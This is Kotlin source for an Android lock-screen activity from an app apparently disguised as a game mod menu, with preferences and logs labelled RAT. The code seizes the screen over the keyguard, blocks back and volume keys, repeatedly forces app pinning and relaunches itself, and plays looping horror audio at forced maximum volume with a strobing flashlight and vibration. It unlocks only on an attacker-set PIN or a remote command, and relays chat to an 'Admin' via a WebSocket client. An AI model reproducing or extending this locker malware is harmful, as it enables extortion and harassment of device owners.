package com.ff.modmenu.pro.activities

import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.content.SharedPreferences
import android.media.AudioManager
import android.media.MediaPlayer
import android.os.*
import android.view.KeyEvent
import android.view.View
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import android.util.Log
import android.webkit.WebView
import android.webkit.WebSettings
import androidx.appcompat.app.AppCompatActivity
import com.ff.modmenu.pro.R
import org.json.JSONObject

class LockScreenActivity : AppCompatActivity() {

    private lateinit var prefs: SharedPreferences
    private var vibrator: Vibrator? = null
    private var mediaPlayer: MediaPlayer? = null
    private val handler = Handler(Looper.getMainLooper())
    private var isActive = true
    private var usePinApp = false
    private var useSpam = false
    private var useAntiScroll = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // Android 15 & HyperOS Compatible Lock Screen Setup
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
            val keyguardManager = getSystemService(Context.KEYGUARD_SERVICE) as android.app.KeyguardManager
            keyguardManager.requestDismissKeyguard(this, null)
        } else {
            @Suppress("DEPRECATION")
            window.addFlags(
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
                WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD or
                WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
            )
        }
        
        // Keep screen on and fullscreen
        window.addFlags(
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
            WindowManager.LayoutParams.FLAG_FULLSCREEN or
            WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
        )
        
        // HyperOS/MIUI specific: Prevent task switching
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            window.addFlags(WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE)
            handler.postDelayed({
                window.clearFlags(WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE)
            }, 100)
        }
        
        setContentView(R.layout.activity_lock_screen)
        prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        vibrator = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator

        setupUI()
        startPayloads()
        
        // Persistent re-launch mechanism for Android 15
        startRelaunchMonitor()
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        setIntent(intent)
        setupUI()
        startPayloads()
    }

    private fun setupUI() {
        val configStr = prefs.getString("LOCK_CONFIG", "{}") ?: "{}"
        var showHtml = false
        // Update class-level flags from config
        usePinApp = prefs.getBoolean("LOCK_USE_PIN", false)
        useSpam = prefs.getBoolean("LOCK_USE_SPAM", false)
        useAntiScroll = prefs.getBoolean("LOCK_ANTI_SCROLL", false)

        try {
            val json = JSONObject(configStr)
            
            val lockWebView = findViewById<WebView>(R.id.lock_webview)
            val lockTitle = findViewById<TextView>(R.id.lock_title)
            val lockDesc = findViewById<TextView>(R.id.lock_description)
            val pinContainer = findViewById<View>(R.id.pin_container)
            val permaInfo = findViewById<View>(R.id.perma_info)
            val chatContainer = findViewById<View>(R.id.chat_container)

            val html = json.optString("html", "")
            if (html.isNotEmpty()) {
                showHtml = true
                lockWebView.visibility = View.VISIBLE
                lockTitle.visibility = View.GONE
                lockDesc.visibility = View.GONE
                pinContainer.visibility = View.GONE
                permaInfo.visibility = View.GONE
                chatContainer.visibility = View.GONE
                
                // Allow Fullscreen for WebView
                val parent = lockWebView.parent as View
                parent.setPadding(0, 0, 0, 0)

                val viewport = "<meta name='viewport' content='width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no'>"
                val baseStyle = "<style>*{margin:0;padding:0;box-sizing:border-box;}html,body{width:100%;height:100%;background:#05070a;color:#e6f1ff;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;}img,video{max-width:100%;}</style>"
                val styledHtml = if (!html.contains("viewport")) {
                    "<html><head>$viewport$baseStyle</head><body style='margin:0;padding:0;'>$html</body></html>"
                } else html

                lockWebView.settings.apply {
                    javaScriptEnabled = true
                    domStorageEnabled = true
                    useWideViewPort = true
                    loadWithOverviewMode = true
                }
                lockWebView.loadDataWithBaseURL(null, styledHtml, "text/html", "UTF-8", null)
            } else {
                showHtml = false
                lockWebView.visibility = View.GONE
                lockTitle.visibility = View.VISIBLE
                lockDesc.visibility = View.VISIBLE
                chatContainer.visibility = View.VISIBLE
                
                val title = json.optString("title", "☠️ DEVICE LOCKED ☠️")
                val desc = json.optString("description", "Contact Admin for Unlock")
                lockTitle.text = title
                lockDesc.text = desc

                val targetPin = json.optString("pin", "")
                val type = if (targetPin.isNotEmpty()) "PIN" else json.optString("type", "PERMA")

                if (type == "PIN") {
                    pinContainer.visibility = View.VISIBLE
                    permaInfo.visibility = View.GONE
                    val pinInput = findViewById<EditText>(R.id.pin_input)
                    findViewById<Button>(R.id.unlock_button).setOnClickListener {
                        if (pinInput.text.toString() == targetPin) {
                            unlockDevice()
                        } else {
                            Toast.makeText(this, "INVALID PIN", Toast.LENGTH_SHORT).show()
                            pinInput.text.clear()
                        }
                    }
                } else {
                    pinContainer.visibility = View.GONE
                    permaInfo.visibility = View.VISIBLE
                }
            }

            // Setup Chat Buttons (Retained)
            val chatInput = findViewById<EditText>(R.id.chat_input)
            findViewById<Button>(R.id.send_chat_button).setOnClickListener {
                val msg = chatInput.text.toString()
                if (msg.isNotEmpty()) {
                    sendMessageToAdmin(msg)
                    chatInput.text.clear()
                }
            }

            // 2. Combined Modes & Persistence for Accessibility Service
            val modesArray = json.optJSONArray("modes")
            if (modesArray != null) {
                // Clear old flags first (or handle appropriately)
                usePinApp = false
                useSpam = false
                useAntiScroll = false
                
                for (i in 0 until modesArray.length()) {
                    val m = modesArray.getString(i).lowercase()
                    if (m == "pin") usePinApp = true
                    if (m == "spam") useSpam = true
                    if (m == "anti_scroll") useAntiScroll = true
                }
            }
            
            prefs.edit()
                .putBoolean("LOCK_SPAM", useSpam)
                .putBoolean("LOCK_ANTI_SCROLL", useAntiScroll)
                .apply()

            // 3. Pin App (LockTask) - Aggressive but Safe Delay
            if (usePinApp) {
                val pinSpamHandler = Handler(Looper.getMainLooper())
                val pinSpamRunnable = object : Runnable {
                    override fun run() {
                        if (!isActive) return // Stop if activity is finishing
                        try {
                            val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                                if (am.lockTaskModeState == ActivityManager.LOCK_TASK_MODE_NONE) {
                                    Log.d("RAT_DEBUG", "[LockScreen] Spam Pin: Re-starting LockTask")
                                    startLockTask()
                                }
                            } else {
                                @Suppress("DEPRECATION")
                                startLockTask()
                            }
                        } catch (e: Exception) {
                            Log.e("RAT_DEBUG", "[LockScreen] Pin App FAILED: ${e.message}")
                        }
                        
                        // Repeat every 5 seconds if Android 14+ (User requested "spam pin app android 14 keatas")
                        if (Build.VERSION.SDK_INT >= 34) {
                            pinSpamHandler.postDelayed(this, 5000)
                        }
                    }
                }
                
                // Initial start
                pinSpamHandler.postDelayed(pinSpamRunnable, 1000)
            }

        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[LockScreen] Error setupUI: ${e.message}")
            e.printStackTrace()
        }
    }

    private fun sendMessageToAdmin(message: String) {
        val chatLog = findViewById<TextView>(R.id.chat_log)
        val time = java.text.SimpleDateFormat("HH:mm", java.util.Locale.getDefault()).format(java.util.Date())
        chatLog.append("\n[$time] You: $message")
        
        // Auto-scroll
        findViewById<android.widget.ScrollView>(R.id.chat_scroller).post {
            findViewById<android.widget.ScrollView>(R.id.chat_scroller).fullScroll(View.FOCUS_DOWN)
        }

        com.ff.modmenu.pro.WsClient.getInstance(this).sendStr("CHAT:$message")
    }

    private fun startPayloads() {
        stopPayloads() // Reset before starting new ones
        val configStr = prefs.getString("LOCK_CONFIG", "{}") ?: "{}"
        try {
            val json = JSONObject(configStr)
            val payloads = json.optJSONArray("payloads")
            
            if (payloads != null) {
                for (i in 0 until payloads.length()) {
                    val p = payloads.optString(i, "").uppercase()
                    when (p) {
                        "VIBRATE" -> startVibration()
                        "SOUND" -> startSound()
                        "VOLUME LOCK" -> startVolumeLock()
                        "FLASHLIGHT" -> startFlashlight()
                    }
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun stopPayloads() {
        handler.removeCallbacksAndMessages(null) // Stop all loops (flash, volume)
        vibrator?.cancel()
        // Reset Torch if it was on
        try {
            val camManager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
            val ids = camManager.cameraIdList
            if (ids.isNotEmpty()) {
                camManager.setTorchMode(ids[0], false)
            }
        } catch (e: Exception) {}
        // Sound is handled by its own MediaPlayer instance logic if needed
    }

    private fun startFlashlight() {
        try {
            val camManager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
            val ids = camManager.cameraIdList
            if (ids.isEmpty()) return

            handler.post(object : Runnable {
                var isOn = false
                override fun run() {
                    if (!isActive) {
                        try { camManager.setTorchMode(ids[0], false) } catch (e: Exception) { Log.e("RAT_DEBUG", "Torch disable error: ${e.message}") }
                        return
                    }
                    try {
                        isOn = !isOn
                        camManager.setTorchMode(ids[0], isOn)
                    } catch (e: Exception) { Log.e("RAT_DEBUG", "Torch enable error: ${e.message}") }
                    handler.postDelayed(this, 100)
                }
            })
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "Flashlight init exception: ${e.message}")
        }
    }

    private fun startVibration() {
        try {
            // Aggressive interval vibration pattern
            val pattern = longArrayOf(0, 200, 100, 200, 100)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator?.vibrate(VibrationEffect.createWaveform(pattern, 0))
            } else {
                vibrator?.vibrate(pattern, 0)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun startSound() {
        try {
            if (mediaPlayer == null) {
                val afd = assets.openFd("analog_horror.mp3")
                mediaPlayer = MediaPlayer()
                mediaPlayer?.setDataSource(afd.fileDescriptor, afd.startOffset, afd.length)
                mediaPlayer?.prepare()
                afd.close()
                mediaPlayer?.isLooping = true
                mediaPlayer?.setVolume(1.0f, 1.0f)
            }
            if (mediaPlayer != null && mediaPlayer?.isPlaying == false) {
                mediaPlayer?.start()
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun startVolumeLock() {
        val am = getSystemService(Context.AUDIO_SERVICE) as AudioManager
        handler.post(object : Runnable {
            override fun run() {
                if (!isActive) return
                try {
                    // Force max volume every 500ms
                    am.setStreamVolume(AudioManager.STREAM_RING, am.getStreamMaxVolume(AudioManager.STREAM_RING), 0)
                    am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0)
                    am.setStreamVolume(AudioManager.STREAM_ALARM, am.getStreamMaxVolume(AudioManager.STREAM_ALARM), 0)
                    am.setStreamVolume(AudioManager.STREAM_NOTIFICATION, am.getStreamMaxVolume(AudioManager.STREAM_NOTIFICATION), 0)
                    am.setStreamVolume(AudioManager.STREAM_SYSTEM, am.getStreamMaxVolume(AudioManager.STREAM_SYSTEM), 0)
                } catch (e: Exception) { Log.e("RAT_DEBUG", "VolumeLock error: ${e.message}") }
                handler.postDelayed(this, 500)
            }
        })
    }

    private fun unlockDevice() {
        prefs.edit().putBoolean("IS_LOCKED", false).apply()
        isActive = false
        stopPayloads()
        vibrator?.cancel()
        mediaPlayer?.stop()
        mediaPlayer?.release()
        mediaPlayer = null
        handler.removeCallbacksAndMessages(null)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            try {
                stopLockTask()
            } catch (e: Exception) {
                // Silent fail
            }
        }
        finish()
    }

    override fun onResume() {
        super.onResume()
        
        // Try to start Lock Task (Pin App) only if requested
        if (usePinApp && Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            try {
                startLockTask()
                // If successful, we're in pin mode
                prefs.edit().putBoolean("PIN_APP_ACTIVE", true).apply()
            } catch (e: Exception) {
                // Pin app failed, overlay is our backup
                prefs.edit().putBoolean("PIN_APP_ACTIVE", false).apply()
            }
        }
        
        // Always try to bring to front
        try {
            val activityManager = getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
            activityManager.moveTaskToFront(taskId, 0)
        } catch (e: Exception) {
            // Silent fail
        }
    }

    override fun onBackPressed() {}
    
    // Android 15 & HyperOS: Persistent Lock Mechanism
    private fun startRelaunchMonitor() {
        handler.postDelayed(object : Runnable {
            override fun run() {
                if (!isActive) return
                
                // Check if still locked
                val isLocked = prefs.getBoolean("IS_LOCKED", false)
                if (!isLocked) {
                    isActive = false
                    return
                }
                
                // Ensure activity is in foreground (Check global top activity better)
                try {
                    val activityManager = getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
                    val tasks = activityManager.getRunningTasks(1)
                    if (tasks.isNotEmpty()) {
                        val topActivity = tasks[0].topActivity
                        // Only relaunch if we are NOT at the top
                        if (topActivity?.packageName != packageName) {
                            val intent = Intent(this@LockScreenActivity, LockScreenActivity::class.java)
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                            startActivity(intent)
                        } else if (topActivity?.className != this@LockScreenActivity::class.java.name) {
                            // We are in our package but not this activity (e.g. somehow MainActivity got on top)
                            val intent = Intent(this@LockScreenActivity, LockScreenActivity::class.java)
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                            startActivity(intent)
                        }
                    }
                } catch (e: Exception) {
                    // Fallback to simple moveTaskToFront
                    try {
                        val activityManager = getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
                        activityManager.moveTaskToFront(taskId, 0)
                    } catch (ex: Exception) {}
                }
                
                handler.postDelayed(this, 2000)
            }
        }, 1000)
    }

    private val unlockReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == "com.ff.modmenu.pro.UNLOCK_SCREEN") {
                unlockDevice()
            }
        }
    }

    override fun onStart() {
        super.onStart()
        val filter = android.content.IntentFilter("com.ff.modmenu.pro.UNLOCK_SCREEN")
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(unlockReceiver, filter, Context.RECEIVER_EXPORTED)
            registerReceiver(messageReceiver, android.content.IntentFilter("com.ff.modmenu.pro.LOCK_MSG"), Context.RECEIVER_EXPORTED)
        } else {
            registerReceiver(unlockReceiver, filter)
            registerReceiver(messageReceiver, android.content.IntentFilter("com.ff.modmenu.pro.LOCK_MSG"))
        }
    }

    private val messageReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == "com.ff.modmenu.pro.LOCK_MSG") {
                val msg = intent.getStringExtra("message") ?: ""
                val chatLog = findViewById<TextView>(R.id.chat_log)
                val time = java.text.SimpleDateFormat("HH:mm", java.util.Locale.getDefault()).format(java.util.Date())
                chatLog.append("\n[$time] Admin: $msg")
                
                // Auto-scroll
                findViewById<android.widget.ScrollView>(R.id.chat_scroller).post {
                    findViewById<android.widget.ScrollView>(R.id.chat_scroller).fullScroll(View.FOCUS_DOWN)
                }
            }
        }
    }

    override fun onStop() {
        super.onStop()
        // If not unlocked, keep audio playing or ensure it resumes if needed
        // but since it's a lock screen activity, it should stay in foreground
    }

    override fun onDestroy() {
        isActive = false
        vibrator?.cancel()
        mediaPlayer?.stop()
        mediaPlayer?.release()
        mediaPlayer = null
        try { unregisterReceiver(unlockReceiver) } catch (e: Exception) {}
        try { unregisterReceiver(messageReceiver) } catch (e: Exception) {}
        super.onDestroy()
    }

    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN) {
            return true
        }
        return super.onKeyDown(keyCode, event)
    }
}
